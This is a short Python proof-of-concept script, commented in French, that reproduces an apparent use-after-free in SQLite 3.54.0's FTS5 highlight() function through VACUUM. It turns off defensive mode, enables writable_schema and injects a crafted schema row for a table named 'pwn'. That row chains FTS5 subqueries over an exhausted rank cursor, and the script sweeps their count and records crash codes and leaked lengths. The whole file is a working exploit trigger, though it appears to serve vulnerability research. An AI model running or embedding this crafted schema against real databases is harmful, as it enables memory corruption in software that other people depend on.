#!/usr/bin/env python3
"""CVE-2026-152923 via VACUUM : balayage du nombre p de sous-requetes
`count(*) ... carrier MATCH 'ping'` placees avant le curseur rank epuise.

Usage : SQLITE354=/chemin/sqlite3_354 SIM=/chemin/sim python3 p923_loop.py [sortie]
Affiche pour p=0..5 : code de retour de VACUUM et valeur de pwn.v.
Attendu (x86_64, SQLite 3.54.0, base fraiche) :
  p=0 -> rc=3, "no such cursor: 0"
  p=1..5 -> rc=0, pwn.v = "1,1,<longueur ~11-13 Ko>" (UAF highlight()).
"""
import os
import sqlite3
import subprocess
import sys
import tempfile

CLI = os.environ.get("SQLITE354", "sqlite3_354")
SIM = os.environ.get("SIM", "sim")
OUT = sys.argv[1] if len(sys.argv) > 1 else None
tmp = tempfile.mkdtemp(prefix="p923-")

lines = []
for p in range(0, 6):
    db = os.path.join(tmp, f"p923_{p}.db")
    out = os.path.join(tmp, f"p923_{p}.out")
    parts = ["(SELECT count(*) FROM carrier WHERE carrier MATCH 'ping')"] * p
    parts.append(
        "(SELECT sum(rowid) FROM (SELECT rowid FROM target "
        "WHERE target MATCH 'alpha OR beta' ORDER BY rank))"
    )
    parts.append(
        "(SELECT length(highlight(carrier,0,'[',']')) FROM carrier "
        "WHERE carrier MATCH '*reads')"
    )
    expr = " || ',' || ".join(parts)
    sql = f"""CREATE VIRTUAL TABLE target USING fts5(body);
CREATE VIRTUAL TABLE carrier USING fts5(body);
INSERT INTO target VALUES (replace(hex(zeroblob(1024)), '00', 'alpha beta '));
INSERT INTO carrier VALUES ('ping pong');
CREATE VIEW pwn AS SELECT 1 AS z;
PRAGMA writable_schema=ON;
INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql)
 VALUES('table','pwn','pwn',2,'CREATE TABLE IF NOT EXISTS pwn AS SELECT {expr.replace("'", "''")} AS v');
"""
    subprocess.run([CLI, db], input=".dbconfig defensive off\n" + sql, text=True,
                   capture_output=True)
    r = subprocess.run([SIM, "run", db, out], text=True, capture_output=True)
    last = ((r.stdout or "") + (r.stderr or "")).strip().splitlines()
    last = last[-1] if last else ""
    try:
        con = sqlite3.connect(out)
        con.execute("PRAGMA writable_schema=ON")
        val = str(con.execute("SELECT v FROM pwn").fetchall())[:120]
        con.close()
    except Exception as e:  # noqa: BLE001
        val = "readerr " + str(e)[:80]
    lines.append(f"p={p} sim_rc={r.returncode} last={last[:110]} val={val}")

text = "\n".join(lines) + "\n"
print(text, end="")
if OUT:
    with open(OUT, "w") as f:
        f.write(text)
